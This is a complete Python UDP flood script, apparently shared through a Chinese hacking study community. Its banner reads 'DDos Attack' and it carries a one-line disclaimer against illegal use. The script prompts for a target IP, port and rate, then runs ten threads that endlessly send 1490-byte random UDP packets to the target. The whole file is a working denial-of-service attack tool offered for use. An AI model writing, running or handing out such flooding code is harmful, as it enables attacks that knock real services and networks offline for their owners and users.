import sys
import os
import time
import socket
import random
import threading
from datetime import datetime

# 获取当前时间
now = datetime.now()
hour = now.hour
minute = now.minute
day = now.day
month = now.month
year = now.year

# 创建 UDP 套接字
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
bytes = random._urandom(1490)  # 生成 1490 字节的随机数据

# 清屏并显示欢迎信息
os.system("clear")
os.system("figlet DDos Attack")
print (" ")
print ("/---------------------------------------------------\\")
print ("|   作者          : Andysun06                       |")
print ("|   作者github    : https://github.com/Andysun06    |")
print ("|   kali-QQ学习群 : 909533854                       |")
print ("|   版本          : V1.1.0                          |")
print ("|   严禁转载，程序教程仅发布在CSDN（用户Andysun06）   |")
print ("\\---------------------------------------------------/")
print (" ")
print (" -----------------[请勿用于违法用途]----------------- ")
print (" ")

# 获取用户输入
ip = input("请输入 IP     : ")
port = int(input("攻击端口      : "))
sd = int(input("攻击速度(1~1000) : "))

# 清屏
os.system("clear")

sent = 0

# 发送数据包的线程函数
def send_packets():
    global sent
    while True:
        sock.sendto(bytes, (ip, port))  # 向目标发送 UDP 数据包
        sent += 1
        print(f"已发送 {sent} 个数据包到 {ip} 端口 {port}")
        time.sleep((1000 - sd) / 2000)  # 控制发送速率

# 获取并发线程数（默认设置为 10 线程）
num_threads = 10
threads = []

# 创建并启动多个线程
for _ in range(num_threads):
    thread = threading.Thread(target=send_packets)
    thread.start()
    threads.append(thread)

# 等待所有线程完成（可以选择不加入这部分代码，让线程一直运行）
for thread in threads:
    thread.join()

